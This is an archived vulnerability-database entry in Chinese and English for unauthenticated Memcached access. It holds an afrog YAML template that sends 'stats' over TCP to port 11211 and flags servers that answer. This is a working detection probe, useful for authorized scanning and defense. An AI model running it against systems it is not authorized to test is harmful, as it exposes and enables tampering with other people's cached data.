---
title: 'memcache-unauthorized: Memcache unauthorized'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Memcache
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/memcache-unauth.yaml
biupoc_url: https://poc.biu.life/ti/4952NE0U0tExRT8gmB0QKtU8nhu-mO8XidQ3_gmFxI-kxNrZH9uy-PtLJRvue8G4CciicXU
references:
- https://www.invicti.com/web-application-vulnerabilities/memcached-unauthorized-access-vulnerability
- https://medium.com/@riyanyan2/unsecured-memcached-server-leading-to-sensitive-information-disclosure-dfa2bd2dfdb4
- https://hackviser.com/tactics/pentesting/services/memcached
- https://github.com/aedoo/Memcache-Unauthorized
- https://blog.nsfocus.net/memcache-unauthorized-access-exploit/
- https://www.cnblogs.com/TiramisuPS/p/16476083.html
- https://developer.aliyun.com/article/616754
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Memcache/Memcache%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://blkstone.github.io/2017/11/30/memcached-unauthorized-access/
- https://juejin.cn/post/6950953340914106405
---

# memcache-unauthorized: Memcache unauthorized

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4952NE0U0tExRT8gmB0QKtU8nhu-mO8XidQ3_gmFxI-kxNrZH9uy-PtLJRvue8G4CciicXU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Memcache
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Memcached是一套分布式的高速缓存系统。它以Key-Value（键值对）形式将数据存储在内存中，由于memcached安全设计缺陷，客户端连接memcached服务器后 无需认证就 可读取、修改服务器缓存内容。

## PoC

```yaml
id: memcache-unauthorized

info:
  name: Memcache unauthorized
  author: zan8in
  severity: high
  verified: true
  description: |-
    Memcached是一套分布式的高速缓存系统。它以Key-Value（键值对）形式将数据存储在内存中，由于memcached安全设计缺陷，客户端连接memcached服务器后 无需认证就 可读取、修改服务器缓存内容。
  tags: memcache,unauth
  created: 2023/05/16

set:
  hostname: request.url.host
  host: request.url.domain
rules:
  r0:
    request:
      type: tcp
      host: "{{hostname}}"
      data: "stats\n"
    expression: response.raw.ibcontains(b'STAT pid')
  r1:
    request:
      type: tcp
      host: "{{host}}:11211"
      data: "stats\n"
    expression: response.raw.ibcontains(b'STAT pid')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_memcache-unauthorized-memcache-unauthorized.yaml`](../../pocs/2025/2025_memcache-unauthorized-memcache-unauthorized.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/memcache-unauth.yaml
- https://www.invicti.com/web-application-vulnerabilities/memcached-unauthorized-access-vulnerability
- https://medium.com/@riyanyan2/unsecured-memcached-server-leading-to-sensitive-information-disclosure-dfa2bd2dfdb4
- https://hackviser.com/tactics/pentesting/services/memcached
- https://github.com/aedoo/Memcache-Unauthorized
- https://blog.nsfocus.net/memcache-unauthorized-access-exploit/
- https://www.cnblogs.com/TiramisuPS/p/16476083.html
- https://developer.aliyun.com/article/616754
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Memcache/Memcache%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE/
- https://blkstone.github.io/2017/11/30/memcached-unauthorized-access/
- https://juejin.cn/post/6950953340914106405
